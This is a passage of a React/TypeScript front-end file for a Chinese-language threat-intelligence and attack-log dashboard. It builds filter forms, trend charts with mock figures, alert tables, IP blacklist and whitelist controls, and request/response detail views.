                        <LabelInput
                            label="被攻击IP"
                            placeholder="请输入被攻击IP"
                            allowClear
                        />
                    </Form.Item>
                </Col>
                <Col span={6}>
                    <Form.Item name="intelSource" style={{ marginBottom: 0 }}>
                        <LabelSelect
                            label="命中情报源"
                            allowClear
                            placeholder="请选择情报源"
                            options={FILTER_OPTIONS.intelSource.map(item => ({ label: item, value: item }))}
                        />
                    </Form.Item>
                </Col>
                <Col span={6} style={{ display: 'flex', alignItems: 'flex-end', paddingBottom: 2 }}>
                    <Form.Item style={{ marginBottom: 0 }}>
                        <Space>
                            <Button type="primary" htmlType="submit" icon={<SearchOutlined />}>
                                搜索
                            </Button>
                            <Button onClick={handleReset} icon={<ReloadOutlined />}>
                                重置
                            </Button>
                            <Button onClick={() => toggleModal('isFilterModalVisible')} icon={<SaveOutlined />}>
                                保存条件
                            </Button>
                            <Button
                                icon={<StarOutlined />}
                                onClick={() => toggleModal('isIpDrawerVisible')}
                            >
                                IP收藏
                            </Button>
                        </Space>
                    </Form.Item>
                </Col>
            </Row>
        </Form>
    );

    const renderAlertFilterForm = () => (
        <Form form={alertForm} onFinish={handleAlertFilter} style={{ marginBottom: 24 }}>
            <Row gutter={[16, 16]}>
                <Col span={6}>
                    <Form.Item name="quickSearch" style={{ marginBottom: 0 }}>
                        <LabelSelect label="快捷搜索" placeholder="请选择" />
                    </Form.Item>
                </Col>
                <Col span={6}>
                    <Form.Item name="attackIp" style={{ marginBottom: 0 }}>
                        <LabelInput label="攻击IP" placeholder="请输入攻击IP" allowClear />
                    </Form.Item>
                </Col>
                <Col span={6}>
                    <Form.Item name="location" style={{ marginBottom: 0 }}>
                        <LabelCascader label="归属地" options={locationOptions} placeholder="请选择" />
                    </Form.Item>
                </Col>
                <Col span={6}>
                    <Form.Item name="targetIp" style={{ marginBottom: 0 }}>
                        <LabelInput label="被攻击IP" placeholder="请输入被攻击IP" allowClear />
                    </Form.Item>
                </Col>
                <Col span={6}>
                    <Form.Item name="intelType" style={{ marginBottom: 0 }}>
                        <LabelSelect
                            label="威胁类型"
                            allowClear
                            placeholder="请选择威胁类型"
                            options={FILTER_OPTIONS.intelType.map(item => ({ label: item, value: item }))}
                        />
                    </Form.Item>
                </Col>
                <Col span={6}>
                    <Form.Item name="threatLevel" style={{ marginBottom: 0 }}>
                        <LabelSelect
                            label="威胁等级"
                            allowClear
                            placeholder="请选择威胁等级"
                            options={FILTER_OPTIONS.threatLevel.map(item => ({ label: item, value: item }))}
                        />
                    </Form.Item>
                </Col>
                <Col span={6}>
                    <Form.Item name="action" style={{ marginBottom: 0 }}>
                        <LabelSelect
                            label="处理动作"
                            allowClear
                            placeholder="请选择处理动作"
                            options={FILTER_OPTIONS.action.map(item => ({ label: item, value: item }))}
                        />
                    </Form.Item>
                </Col>
                <Col span={6}>
                    <Form.Item name="intelSource" style={{ marginBottom: 0 }}>
                        <LabelSelect
                            label="命中情报源"
                            allowClear
                            placeholder="请选择情报源"
                            options={FILTER_OPTIONS.intelSource.map(item => ({ label: item, value: item }))}
                        />
                    </Form.Item>
                </Col>
                <Col span={24}>
                    <Form.Item style={{ marginBottom: 0 }}>
                        <Space>
                            <Button type="primary" htmlType="submit" icon={<SearchOutlined />}>
                                搜索
                            </Button>
                            <Button onClick={handleAlertReset} icon={<ReloadOutlined />}>
                                重置
                            </Button>
                            <Button onClick={() => toggleModal('isFilterModalVisible')} icon={<SaveOutlined />}>
                                保存条件
                            </Button>
                            <Button icon={<StarOutlined />} onClick={() => toggleModal('isIpDrawerVisible')}>
                                IP收藏
                            </Button>
                        </Space>
                    </Form.Item>
                </Col>
            </Row>
        </Form>
    );

    const renderAlertDetailCard = ({ withIntelAnalysis = false, title = '告警详情' }: { withIntelAnalysis?: boolean; title?: string } = {}) => (
        <Card title={title} style={{ marginBottom: 16 }} styles={{ body: { padding: '24px 6px' } }}>
            <AttackPathVisualization
                attackerInfo={{
                    ip: selectedLog?.attackIp || '',
                    location: selectedLog?.location || '',
                    firstAttackTime: selectedLog?.firstAttackTime,
                    attackTimeLabel: withIntelAnalysis ? '首次攻击时间' : '攻击时间',
                }}
                deviceInfo={{
                    intelSource: selectedLog?.intelSource || '',
                    lastAttackTime: withIntelAnalysis ? selectedLog?.lastAttackTime : undefined,
                }}
                victimInfo={{
                    ip: selectedLog?.targetIp || '',
                    assetGroup: selectedLog?.assetGroup || '默认资产组',
                }}
                threatLevel={selectedLog?.threatLevel || ''}
                action={selectedLog?.action || ''}
                threatLevelLabel={withIntelAnalysis ? '风险级别' : '威胁等级'}
                showAction={!withIntelAnalysis}
                alertLevel={selectedLog?.alertLevel || '线索'}
                successCount={selectedLog?.successCount || 0}
                attemptCount={selectedLog?.attemptCount || 0}
                onAddToBlacklist={(ip) => {
                    setSelectedLog({ ...selectedLog, attackIp: ip });
                    setListType('black');
                    setTimeModalVisible(true);
                }}
                onAddToWhitelist={(ip) => {
                    setSelectedLog({ ...selectedLog, attackIp: ip });
                    setListType('white');
                    setTimeModalVisible(true);
                }}
            />
            <div style={{ marginTop: 14, padding: '0 20px' }}>
                <div style={{ marginBottom: 8 }}>
                    <span style={{ color: 'rgba(0, 0, 0, 0.45)', fontSize: '14px' }}>情报标签：</span>
                </div>
                <div style={{
                    backgroundColor: '#fafafa',
                    padding: '12px 16px',
                    borderRadius: '4px',
                    display: 'flex',
                    flexWrap: 'wrap',
                    gap: '8px'
                }}>
                    {selectedLog?.tags?.map((tag: string, index: number) => (
                        <Tag
                            key={index}
                            color="geekblue"
                            bordered={false}
                            style={{ margin: 0 }}
                        >
                            {tag}
                        </Tag>
                    ))}
                    {(!selectedLog?.tags || selectedLog.tags.length === 0) && (
                        <span style={{ color: 'rgba(0, 0, 0, 0.25)' }}>暂无情报标签</span>
                    )}
                </div>

                {withIntelAnalysis && (
                    <>
                        <div style={{ marginTop: 14, marginBottom: 8 }}>
                            <span style={{ color: 'rgba(0, 0, 0, 0.45)', fontSize: '14px' }}>告警分析：</span>
                        </div>
                        <div style={{
                            padding: '12px 16px',
                            background: '#fafafa',
                            borderRadius: '4px'
                        }}>
                            <Typography.Paragraph style={{ marginBottom: '8px' }}>
                                <Typography.Text strong>{selectedLog?.attackIp}</Typography.Text> 根据情报显示，此IP处于<Typography.Text strong> 持续活跃期</Typography.Text> ，近期攻击过<Typography.Text strong> 中****院、北****司 </Typography.Text>等单位组织，常见的攻击手法包括但不限于<Typography.Text strong> SQL注入、钓鱼 </Typography.Text>等，偏好的攻击行业包括<Typography.Text strong> 航天、能源 </Typography.Text>等，历史上关联过<Typography.Text strong> 海莲花 </Typography.Text>组织。
                            </Typography.Paragraph>
                            <Typography.Paragraph style={{ marginBottom: '8px' }}>
                                在本次攻击链路中，共计攻击<Typography.Text strong> 143次</Typography.Text> ，其中尝试行为<Typography.Text strong> 34次 </Typography.Text>，未知行为<Typography.Text strong> 76次 </Typography.Text>，成功攻击<Typography.Text strong> 33次 </Typography.Text>。
                            </Typography.Paragraph>
                            <Typography.Paragraph style={{ marginBottom: '8px' }}>
                                此IP最近攻击我方资产共计<Typography.Text strong style={{ color: '#ff4d4f' }}> 1023 </Typography.Text>次，其攻击行为偏好<Typography.Text strong> 命令注入，反序列化漏洞 </Typography.Text>等，且提供完整的证据链信息。针对<Typography.Text strong> {selectedLog?.attackIp} </Typography.Text>建议处置为加入黑名单，建议时间为<Typography.Text strong style={{ color: '#ff4d4f' }}> 1个月 </Typography.Text>。
                            </Typography.Paragraph>
                        </div>
                    </>
                )}
            </div>
        </Card>
    );

    // 返回JSX
    return (
        <div>
            <AttackTrendCard
                trendData={[
                    { date: '2025年1月7日', high: 934, medium: 1498, low: 3065 },
                    { date: '2025年1月8日', high: 856, medium: 1389, low: 2987 },
                    { date: '2025年1月9日', high: 912, medium: 1456, low: 3123 },
                    { date: '2025年1月10日', high: 934, medium: 1498, low: 3065 },
                    { date: '2025年1月11日', high: 856, medium: 1389, low: 2987 },
                    { date: '2025年1月12日', high: 912, medium: 1456, low: 3123 },
                    { date: '2025年1月13日', high: 934, medium: 1498, low: 3065 },
                ]}
                intelTypeData={[
                    { type: '注入攻击', count: 3567, percentage: 35.67 },
                    { type: 'XSS攻击', count: 2845, percentage: 28.45 },
                    { type: '暴力破解', count: 1789, percentage: 17.89 },
                    { type: '僵尸网络', count: 1234, percentage: 12.34 },
                    { type: '漏洞利用', count: 565, percentage: 5.65 },
                    { type: '其他攻击', count: 432, percentage: 4.32 },
                    { type: 'SQL注入', count: 298, percentage: 2.98 },
                    { type: '命令注入', count: 256, percentage: 2.56 },
                    { type: '文件包含', count: 189, percentage: 1.89 },
                    { type: '目录遍历', count: 145, percentage: 1.45 }
                ]}
            />

            {/* 筛选和表格区域 */}
            <Card
                style={{
                    backgroundColor: 'white',
                    position: 'relative',
                    zIndex: 1
                }}
                tabList={[
                    { key: 'intelligence', tab: '聚合分析' },
                    { key: 'alert', tab: '告警日志' },
                ]}
                activeTabKey={activeMainTab}
                onTabChange={(key) => setActiveMainTab(key as 'intelligence' | 'alert')}
            >
                {activeMainTab === 'intelligence' ? (
                    <>
                        {renderFilterForm()}
                        <div style={{ marginBottom: 16 }}>
                            <Button icon={<DeleteOutlined />} onClick={handleClearIntelligence}>
                                清空
                            </Button>
                        </div>

                        <div style={{ position: 'relative' }}>
                            <Table
                                columns={columns}
                                dataSource={filteredData}
                                scroll={{
                                    x: 1720,
                                    scrollToFirstRowOnChange: true
                                }}
                                pagination={{
                                    total: filteredData.length,
                                    pageSize: 10,
                                    showSizeChanger: true,
                                    showQuickJumper: true,
                                    showTotal: (total) => `共 ${total} 条记录`,
                                }}
                                className="attack-logs-table"
                            />
                        </div>
                    </>
                ) : (
                    <>
                        {renderAlertFilterForm()}
                        <div style={{ marginBottom: 16 }}>
                            <Space>
                                <Button icon={<ExportOutlined />}>
                                    导出
                                </Button>
                                <Button icon={<DeleteOutlined />} onClick={handleClearAlert}>
                                    清空
                                </Button>
                            </Space>
                            {alertSelectedRows.length > 0 && (
                                <Alert
                                    message={
                                        <span>
                                            已选择{' '}
                                            <span style={{ color: '#1677ff', fontWeight: 700 }}>{alertSelectedRows.length}</span>
                                            {' '}条，总计:{' '}
                                            <span style={{ color: '#1677ff', fontWeight: 700 }}>{filteredAlertData.length}</span>
                                            {' '}条，单次导出最大限制为 50 万条
                                        </span>
                                    }
                                    type="info"
                                    showIcon
                                    style={{ marginTop: 12 }}
                                />
                            )}
                        </div>
                        <Table
                            columns={alertColumns}
                            dataSource={filteredAlertData}
                            rowSelection={{
                                selectedRowKeys: alertSelectedRows.map(row => row.key),
                                onChange: (_, rows) => setAlertSelectedRows(rows),
                                columnWidth: 50
                            }}
                            scroll={{
                                x: 1720,
                                scrollToFirstRowOnChange: true
                            }}
                            pagination={{
                                total: filteredAlertData.length,
                                pageSize: 10,
                                showSizeChanger: true,
                                showQuickJumper: true,
                                showTotal: (total) => `共 ${total} 条记录`,
                            }}
                            className="attack-logs-table"
                        />
                    </>
                )}
            </Card>

            {/* 添加 IP收藏夹抽屉组件 */}
            <Drawer
                title="IP收藏"
                placement="right"
                width={600}
                onClose={() => toggleModal('isIpDrawerVisible')}
                open={modalState.isIpDrawerVisible}
            >
                <Row gutter={[16, 16]} style={{ marginBottom: 16 }}>
                    <Col flex="auto">
                        <Input placeholder="请输入IP地址" />
                    </Col>
                    <Col>
                        <Button type="primary">搜索</Button>
                    </Col>
                </Row>

                <Table
                    columns={[
                        {
                            title: 'IP',
                            dataIndex: 'ip',
                            key: 'ip',
                        },
                        {
                            title: '类型',
                            dataIndex: 'type',
                            key: 'type',
                            render: (text: string) => (
                                <Tag color="blue" bordered={false}>{text}</Tag>
                            )
                        },
                        {
                            title: '操作',
                            key: 'action',
                            render: () => (
                                <Button
                                    type="link"
                                    danger
                                >
                                    删除
                                </Button>
                            )
                        }
                    ]}
                    dataSource={[
                        {
                            key: '1',
                            ip: '192.168.1.100',
                            type: '攻击IP'
                        },
                        {
                            key: '2',
                            ip: '10.0.0.123',
                            type: '被攻击IP'
                        },
                        {
                            key: '3',
                            ip: '172.16.0.50',
                            type: '攻击IP'
                        },
                        {
                            key: '4',
                            ip: '192.168.0.234',
                            type: '被攻击IP'
                        }
                    ]}
                    pagination={false}
                />
            </Drawer>

            {/* 添加保存筛选条件的 Modal */}
            <Modal
                title="保存搜索条件"
                open={modalState.isFilterModalVisible}
                onOk={handleSaveFilter}
                onCancel={() => {
                    toggleModal('isFilterModalVisible');
                    setFilterName('');
                }}
                okText="保存"
                cancelText="取消"
            >
                <Form layout="vertical">
                    <Form.Item style={{ marginBottom: 0 }}>
                        <LabelInput
                            label="条件名称"
                            required
                            placeholder="请输入条件名称"
                            value={filterName}
                            onChange={(e: React.ChangeEvent<HTMLInputElement>) => setFilterName(e.target.value)}
                        />
                    </Form.Item>
                </Form>
            </Modal>

            <Drawer
                title={
                    <div style={{ display: 'flex', alignItems: 'center', justifyContent: 'space-between' }}>
                        <Typography.Title level={4} style={{ margin: 0, fontSize: '18px' }}>
                            {detailSourceTab === 'intelligence' ? '聚合分析' : '告警日志'}
                        </Typography.Title>
                    </div>
                }
                placement="right"
                width="clamp(1000px, 50%, 100%)"
                onClose={() => setSelectedLog(null)}
                open={!!selectedLog}
            >
                {detailSourceTab === 'alert' ? (
                    <Tabs
                        activeKey={alertDetailTab}
                        onChange={(key) => setAlertDetailTab(key as 'alertLogDetail' | 'intelTraceability')}
                        style={{ marginBottom: 16 }}
                        items={[
                            {
                                key: 'alertLogDetail',
                                label: '告警日志详情',
                                children: renderAlertDetailCard(),
                            },
                            {
                                key: 'intelTraceability',
                                label: '情报溯源',
                                children: (
                                    <Empty description="暂无情报溯源内容" />
                                ),
                            },
                        ]}
                    />
                ) : (
                    renderAlertDetailCard({ withIntelAnalysis: true, title: '告警概览' })
                )}

                {detailSourceTab === 'alert' ? (
                    alertDetailTab === 'alertLogDetail' ? (
                        <Card title="日志详情">
                            <Space direction="vertical" style={{ width: '100%' }} size="large">
                                <Card title="请求地址">
                                    <div style={{ display: 'flex', alignItems: 'center', justifyContent: 'space-between', gap: '12px' }}>
                                        <div style={{ display: 'flex', alignItems: 'center', gap: '8px', minWidth: 0 }}>
                                            <Tag
                                                color={getProtocolColor(selectedLog?.requestInfo?.protocol || '')}
                                                bordered={false}
                                            >
                                                {(selectedLog?.requestInfo?.protocol || 'unknown').toUpperCase()}
                                            </Tag>
                                            <Tag color="green" bordered={false}>
                                                {selectedLog?.requestInfo?.method || 'GET'}
                                            </Tag>
                                            <Typography.Text copyable>
                                                {selectedLog?.requestInfo?.url || selectedLog?.targetIp || ''}
                                            </Typography.Text>
                                            {selectedLog?.responseInfo?.statusCode && (
                                                <Tag color="gold" bordered={false}>
                                                    {selectedLog.responseInfo.statusCode}
                                                </Tag>
                                            )}
                                        </div>
                                        {selectedPermissions.includes('pacp_retention') && (
                                            <Button
                                                type="link"
                                                onClick={() => message.info('正在准备下载PCAP包...')}
                                                style={{ padding: 0, flexShrink: 0 }}
                                            >
                                                下载PCAP
                                            </Button>
                                        )}
                                    </div>
                                </Card>

                                {selectedLog?.requestInfo && (
                                    <Card title="请求信息">
                                        <Tabs
                                            items={[
                                                {
                                                    key: 'headers',
                                                    label: '请求头',
                                                    children: (
                                                        <Table
                                                            columns={[
                                                                { title: '名称', dataIndex: 'name', key: 'name' },
                                                                { title: '值', dataIndex: 'value', key: 'value' },
                                                            ]}
                                                            dataSource={Object.entries(selectedLog.requestInfo.headers).map(([key, value], index: number) => ({
                                                                key: index,
                                                                name: key,
                                                                value: value
                                                            }))}
                                                            pagination={false}
                                                            size="small"
                                                        />
                                                    ),
                                                },
                                                {
                                                    key: 'body',
                                                    label: '请求体',
                                                    children: (
                                                        <pre style={{ whiteSpace: 'pre-wrap', wordWrap: 'break-word' }}>
                                                            {selectedLog.requestInfo.body ? JSON.stringify(selectedLog.requestInfo.body, null, 2) : ''}
                                                        </pre>
                                                    ),
                                                },
                                                {
                                                    key: 'params',
                                                    label: '请求参数',
                                                    children: <Empty description="暂无数据" />,
                                                },
                                            ]}
                                        />
                                    </Card>
                                )}

                                {selectedLog?.responseInfo && (
                                    <Card title="响应信息">
                                        <Tabs
                                            items={[
                                                {
                                                    key: 'headers',
                                                    label: '响应头',
                                                    children: (
                                                        <Table
                                                            columns={[
                                                                { title: '名称', dataIndex: 'name', key: 'name' },
                                                                { title: '值', dataIndex: 'value', key: 'value' },
                                                            ]}
                                                            dataSource={Object.entries(selectedLog.responseInfo.headers).map(([key, value], index: number) => ({
                                                                key: index,
                                                                name: key,
                                                                value: value
                                                            }))}
                                                            pagination={false}
                                                            size="small"
                                                        />
                                                    ),
                                                },
                                                {
                                                    key: 'body',
                                                    label: '响应体',
                                                    children: (
                                                        <pre style={{ whiteSpace: 'pre-wrap', wordWrap: 'break-word' }}>
                                                            {selectedLog.responseInfo.body ? JSON.stringify(selectedLog.responseInfo.body, null, 2) : ''}
                                                        </pre>
                                                    ),
                                                },
                                            ]}
                                        />
                                    </Card>
                                )}

                                {selectedLog?.localVerification && (
                                    <Card title="二次本地校准">
                                        <div style={{ display: 'flex', flexDirection: 'column', gap: '16px' }}>
                                            <div style={{ display: 'flex', alignItems: 'center', gap: '8px' }}>
                                                <Typography.Text strong style={{ width: '80px' }}>威胁等级：</Typography.Text>
                                                <Tag color={selectedLog.threatLevel === '高危' ? 'red' : (selectedLog.threatLevel === '中危' ? 'orange' : 'default')}>
                                                    {selectedLog.threatLevel}
                                                </Tag>
                                            </div>
                                            <div style={{ display: 'flex', gap: '8px' }}>
                                                <Typography.Text strong style={{ width: '80px', flexShrink: 0 }}>行为描述：</Typography.Text>
                                                <Typography.Text>{selectedLog.localVerification.ruleName}</Typography.Text>
                                            </div>
                                            <div style={{ display: 'flex', gap: '8px' }}>
                                                <Typography.Text strong style={{ width: '80px', flexShrink: 0 }}>攻击危害：</Typography.Text>
                                                <Typography.Text>
                                                    {selectedLog.intelTypes?.[0]}攻击可能导致系统安全风险，建议立即进行安全加固和漏洞修复。攻击者可能利用此漏洞获取敏感信息或控制系统权限。
                                                </Typography.Text>
                                            </div>
                                            <div style={{ display: 'flex', gap: '8px' }}>
                                                <Typography.Text strong style={{ width: '80px', flexShrink: 0 }}>Payload：</Typography.Text>
                                                <div style={{ flex: 1, background: '#fafafa', padding: '12px', borderRadius: '4px' }}>
                                                    <Typography.Text code style={{ wordBreak: 'break-all', whiteSpace: 'pre-wrap' }}>
                                                        {(() => {
                                                            const payload = selectedLog.requestInfo?.body?.payload || 'Base64编码的攻击载荷...';
                                                            const highlight = selectedLog.requestInfo?.body?.highlight;
                                                            if (!highlight) return payload;
                                                            const parts = payload.split(highlight);
                                                            if (parts.length === 1) return payload;
                                                            return (
                                                                <>
                                                                    {parts[0]}
                                                                    <span style={{ backgroundColor: '#fff566', color: '#000', padding: '0 2px' }}>
                                                                        {highlight}
                                                                    </span>
                                                                    {parts[1]}
                                                                </>
                                                            );
                                                        })()}
                                                    </Typography.Text>
                                                </div>
                                            </div>
                                        </div>
                                    </Card>
                                )}
                            </Space>
                        </Card>
                    ) : null
                ) : (
                    <Tabs
                        destroyInactiveTabPane
                        items={[
                            ...(detailSourceTab === 'intelligence' ? [{
                                key: 'evidenceChain',
                                label: '关联分析',
                                children: (() => {
                                    const { nodes, edges } = getFlowData();
                                    return (
                                        <>
                                            <div style={{ borderRadius: '6px' }}>
                                                <style dangerouslySetInnerHTML={{ __html: attackPortraitStyles }} />
                                                <div style={{ height: '400px', width: '100%' }} className="attack-portrait-flow">
                                                    <ReactFlow
                                                        nodes={nodes}
                                                        edges={edges}
                                                        nodeTypes={nodeTypes}
                                                        fitView
                                                        fitViewOptions={{ padding: 0.2 }}
                                                        zoomOnScroll={false}
                                                        nodesDraggable={false}
                                                        nodesConnectable={false}
                                                        defaultEdgeOptions={{
                                                            type: 'smoothstep',
                                                            animated: true,
                                                            style: {
                                                                stroke: '#b1b1b7',
                                                                strokeWidth: 1,
                                                                strokeDasharray: '5 5',
                                                            },
                                                            markerEnd: { type: MarkerType.ArrowClosed, color: '#b1b1b7' },
                                                        }}
                                                    >
                                                        <Background />
                                                        <Controls showZoom={true} showFitView={true} showInteractive={false} style={{ margin: '15px' }}>
                                                            <ControlButton onClick={() => setFullscreenModal({ open: true, type: 'evidence' })}>
                                                                <FullscreenOutlined />
                                                            </ControlButton>
                                                        </Controls>
                                                    </ReactFlow>
                                                </div>
                                            </div>
                                        </>
                                    );
                                })(),
                            }] : []),
                            {
                                key: 'logDetail',
                                label: '日志详情',
                                children: (
                                    <Table
                                        dataSource={[
                                            {
                                                key: '1',
                                                threatLevel: selectedLog?.threatLevel || '高危',
                                                intelType: selectedLog?.intelTypes?.[0] || 'SQL注入',
                                                alertTime: selectedLog?.lastAttackTime || '2025-01-22 14:23:45',
                                                targetPort: selectedLog?.targetPort || '8080',
                                                attackResult: '成功',
                                                action: Math.random() > 0.5 ? '阻断' : '监控',
                                            },
                                            {
                                                key: '2',
                                                threatLevel: selectedLog?.threatLevel || '中危',
                                                intelType: selectedLog?.intelTypes?.[1] || selectedLog?.intelTypes?.[0] || '命令注入',
                                                alertTime: dayjs(selectedLog?.lastAttackTime || new Date()).subtract(5, 'minute').format('YYYY-MM-DD HH:mm:ss'),
                                                targetPort: selectedLog?.targetPort || '8080',
                                                attackResult: '尝试',
                                                action: Math.random() > 0.5 ? '阻断' : '监控',
                                            },
                                            {
                                                key: '3',
                                                threatLevel: selectedLog?.threatLevel || '低危',
                                                intelType: selectedLog?.intelTypes?.[2] || selectedLog?.intelTypes?.[0] || 'XSS攻击',
                                                alertTime: dayjs(selectedLog?.lastAttackTime || new Date()).subtract(12, 'minute').format('YYYY-MM-DD HH:mm:ss'),
                                                targetPort: selectedLog?.targetPort || '8080',
                                                attackResult: '未知',
                                                action: Math.random() > 0.5 ? '阻断' : '监控',
                                            },
                                            {
                                                key: '4',
                                                threatLevel: selectedLog?.threatLevel || '中危',
                                                intelType: selectedLog?.intelTypes?.[0] || '反序列化漏洞',
                                                alertTime: dayjs(selectedLog?.lastAttackTime || new Date()).subtract(18, 'minute').format('YYYY-MM-DD HH:mm:ss'),
                                                targetPort: selectedLog?.targetPort || '443',
                                                attackResult: '尝试',
                                                action: Math.random() > 0.5 ? '阻断' : '监控',
                                            },
                                            {
                                                key: '5',
                                                threatLevel: selectedLog?.threatLevel || '高危',
                                                intelType: selectedLog?.intelTypes?.[0] || 'WebShell',
                                                alertTime: dayjs(selectedLog?.lastAttackTime || new Date()).subtract(25, 'minute').format('YYYY-MM-DD HH:mm:ss'),
                                                targetPort: selectedLog?.targetPort || '80',
                                                attackResult: '成功',
                                                action: Math.random() > 0.5 ? '阻断' : '监控',
                                            },
                                        ]}
                                        columns={[
                                            {
                                                title: '告警时间',
                                                dataIndex: 'alertTime',
                                                key: 'alertTime',
                                                width: 200,
                                                sorter: (a: any, b: any) => dayjs(a.alertTime).unix() - dayjs(b.alertTime).unix(),
                                            },
                                            {
                                                title: '威胁等级',
                                                dataIndex: 'threatLevel',
                                                key: 'threatLevel',
                                                width: 120,
                                                sorter: (a: any, b: any) => {
                                                    const levelOrder: Record<string, number> = { '高危': 3, '中危': 2, '低危': 1 };
                                                    return (levelOrder[a.threatLevel] || 0) - (levelOrder[b.threatLevel] || 0);
                                                },
                                                render: (text: string) => {
                                                    const colorMap: { [key: string]: string } = {
                                                        '高危': 'red',
                                                        '中危': 'orange',
                                                        '低危': 'green',
                                                    };
                                                    return <Tag color={colorMap[text] || 'green'} bordered={false}>{text}</Tag>;
                                                },
                                            },
                                            {
                                                title: '威胁类型',
                                                dataIndex: 'intelType',
                                                key: 'intelType',
                                                width: 150,
                                                render: (text: string) => (
                                                    <Tag color="geekblue" bordered={false}>{text}</Tag>
                                                ),
                                            },
                                            {
                                                title: '被攻击端口',
                                                dataIndex: 'targetPort',
                                                key: 'targetPort',
                                                width: 120,
                                            },
                                            {
                                                title: '处理动作',
                                                dataIndex: 'action',
                                                key: 'action',
                                                width: 100,
                                            },
                                            {
                                                title: '攻击结果',
                                                dataIndex: 'attackResult',
                                                key: 'attackResult',
                                                width: 120,
                                                filters: [
                                                    { text: '成功', value: '成功' },
                                                    { text: '尝试', value: '尝试' },
                                                    { text: '未知', value: '未知' },
                                                ],
                                                onFilter: (value: any, record: any) => record.attackResult === value,
                                                render: (text: string) => {
                                                    if (text === '成功') {
                                                        return (
                                                            <Tag color="magenta" bordered={false} icon={<RiFocus2Line size={14} style={{ verticalAlign: 'middle', marginRight: 4, marginTop: -1 }} />}>
                                                                {text}
                                                            </Tag>
                                                        );
                                                    } else if (text === '尝试') {
                                                        return (
                                                            <Tag color="cyan" bordered={false} icon={<RiProhibited2Line size={14} style={{ verticalAlign: 'middle', marginRight: 4, marginTop: -1 }} />}>
                                                                {text}
                                                            </Tag>
                                                        );
                                                    }
                                                    return (
                                                        <Tag color="default" bordered={false} icon={<RiQuestionLine size={14} style={{ verticalAlign: 'middle', marginRight: 4, marginTop: -1 }} />}>
                                                            {text}
                                                        </Tag>
                                                    );
                                                },
                                            },
                                            ...(selectedPermissions.includes('pacp_retention') ? [{
                                                title: '操作',
                                                key: 'operation',
                                                width: 120,
                                                fixed: 'right' as const,
                                                render: () => (
                                                    <Button
                                                        type="link"
                                                        onClick={() => message.info('正在准备下载PCAP包...')}
                                                    >
                                                        下载PCAP
                                                    </Button>
                                                ),
                                            }] : []),
                                        ]}
                                        expandable={{
                                            expandedRowRender: (_record) => (
                                                <div style={{ padding: '16px' }}>
                                                    <Space direction="vertical" style={{ width: '100%' }} size="large">
                                                        <Card title="请求地址">
                                                            <div style={{ display: 'flex', alignItems: 'center', gap: '8px' }}>
                                                                <Tag
                                                                    color={getProtocolColor(selectedLog?.requestInfo?.protocol || '')}
                                                                    bordered={false}
                                                                >
                                                                    {(selectedLog?.requestInfo?.protocol || 'unknown').toUpperCase()}
                                                                </Tag>
                                                                <Tag color="green" bordered={false}>
                                                                    {selectedLog?.requestInfo?.method || 'GET'}
                                                                </Tag>
                                                                <Typography.Text copyable>
                                                                    {selectedLog?.requestInfo?.url || selectedLog?.targetIp || ''}
                                                                </Typography.Text>
                                                                {selectedLog?.responseInfo?.statusCode && (
                                                                    <Tag color="gold" bordered={false}>
                                                                        {selectedLog.responseInfo.statusCode}
                                                                    </Tag>
                                                                )}
                                                            </div>
                                                        </Card>

                                                        {selectedLog?.requestInfo && (
                                                            <Card title="请求信息">
                                                                <div>
                                                                    <Tabs
                                                                        items={[
                                                                            {
                                                                                key: 'headers',
                                                                                label: '请求头',
                                                                                children: (
                                                                                    <Table
                                                                                        columns={[
                                                                                            { title: '名称', dataIndex: 'name', key: 'name' },
                                                                                            { title: '值', dataIndex: 'value', key: 'value' },
                                                                                        ]}
                                                                                        dataSource={Object.entries(selectedLog.requestInfo.headers).map(([key, value], index: number) => ({
                                                                                            key: index,
                                                                                            name: key,
                                                                                            value: value
                                                                                        }))}
                                                                                        pagination={false}
                                                                                        size="small"
                                                                                    />
                                                                                ),
                                                                            },
                                                                            {
                                                                                key: 'body',
                                                                                label: '请求体',
                                                                                children: (
                                                                                    <pre style={{ whiteSpace: 'pre-wrap', wordWrap: 'break-word' }}>
                                                                                        {selectedLog.requestInfo.body ? JSON.stringify(selectedLog.requestInfo.body, null, 2) : ''}
                                                                                    </pre>
                                                                                ),
                                                                            },
                                                                            {
                                                                                key: 'params',
                                                                                label: '请求参数',
                                                                                children: <Empty description="暂无数据" />,
                                                                            },
                                                                        ]}
                                                                    />
                                                                </div>
                                                            </Card>
                                                        )}

                                                        {selectedLog?.responseInfo && (
                                                            <Card title="响应信息">
                                                                <div>
                                                                    <Tabs
                                                                        items={[
                                                                            {
                                                                                key: 'headers',
                                                                                label: '响应头',
                                                                                children: (
                                                                                    <Table
                                                                                        columns={[
                                                                                            { title: '名称', dataIndex: 'name', key: 'name' },
                                                                                            { title: '值', dataIndex: 'value', key: 'value' },
                                                                                        ]}
                                                                                        dataSource={Object.entries(selectedLog.responseInfo.headers).map(([key, value], index: number) => ({
                                                                                            key: index,
                                                                                            name: key,
                                                                                            value: value
                                                                                        }))}
                                                                                        pagination={false}
                                                                                        size="small"
                                                                                    />
                                                                                ),
                                                                            },
                                                                            {
                                                                                key: 'body',
                                                                                label: '响应体',
                                                                                children: (
                                                                                    <pre style={{ whiteSpace: 'pre-wrap', wordWrap: 'break-word' }}>
                                                                                        {selectedLog.responseInfo.body ? JSON.stringify(selectedLog.responseInfo.body, null, 2) : ''}
                                                                                    </pre>
                                                                                ),
                                                                            },
                                                                        ]}
                                                                    />
                                                                </div>
                                                            </Card>
                                                        )}

                                                        {selectedLog?.localVerification && (
                                                            <Card title="二次本地校准">
                                                                <div>
                                                                    <div style={{ display: 'flex', flexDirection: 'column', gap: '16px' }}>
                                                                        <div style={{ display: 'flex', alignItems: 'center', gap: '8px' }}>
                                                                            <Typography.Text strong style={{ width: '80px' }}>威胁等级：</Typography.Text>
                                                                            <Tag color={selectedLog.threatLevel === '高危' ? 'red' : (selectedLog.threatLevel === '中危' ? 'orange' : 'default')}>
                                                                                {selectedLog.threatLevel}
                                                                            </Tag>
                                                                        </div>
                                                                        <div style={{ display: 'flex', gap: '8px' }}>
                                                                            <Typography.Text strong style={{ width: '80px', flexShrink: 0 }}>行为描述：</Typography.Text>
                                                                            <Typography.Text>{selectedLog.localVerification.ruleName}</Typography.Text>
                                                                        </div>
                                                                        <div style={{ display: 'flex', gap: '8px' }}>
                                                                            <Typography.Text strong style={{ width: '80px', flexShrink: 0 }}>攻击危害：</Typography.Text>
                                                                            <Typography.Text>
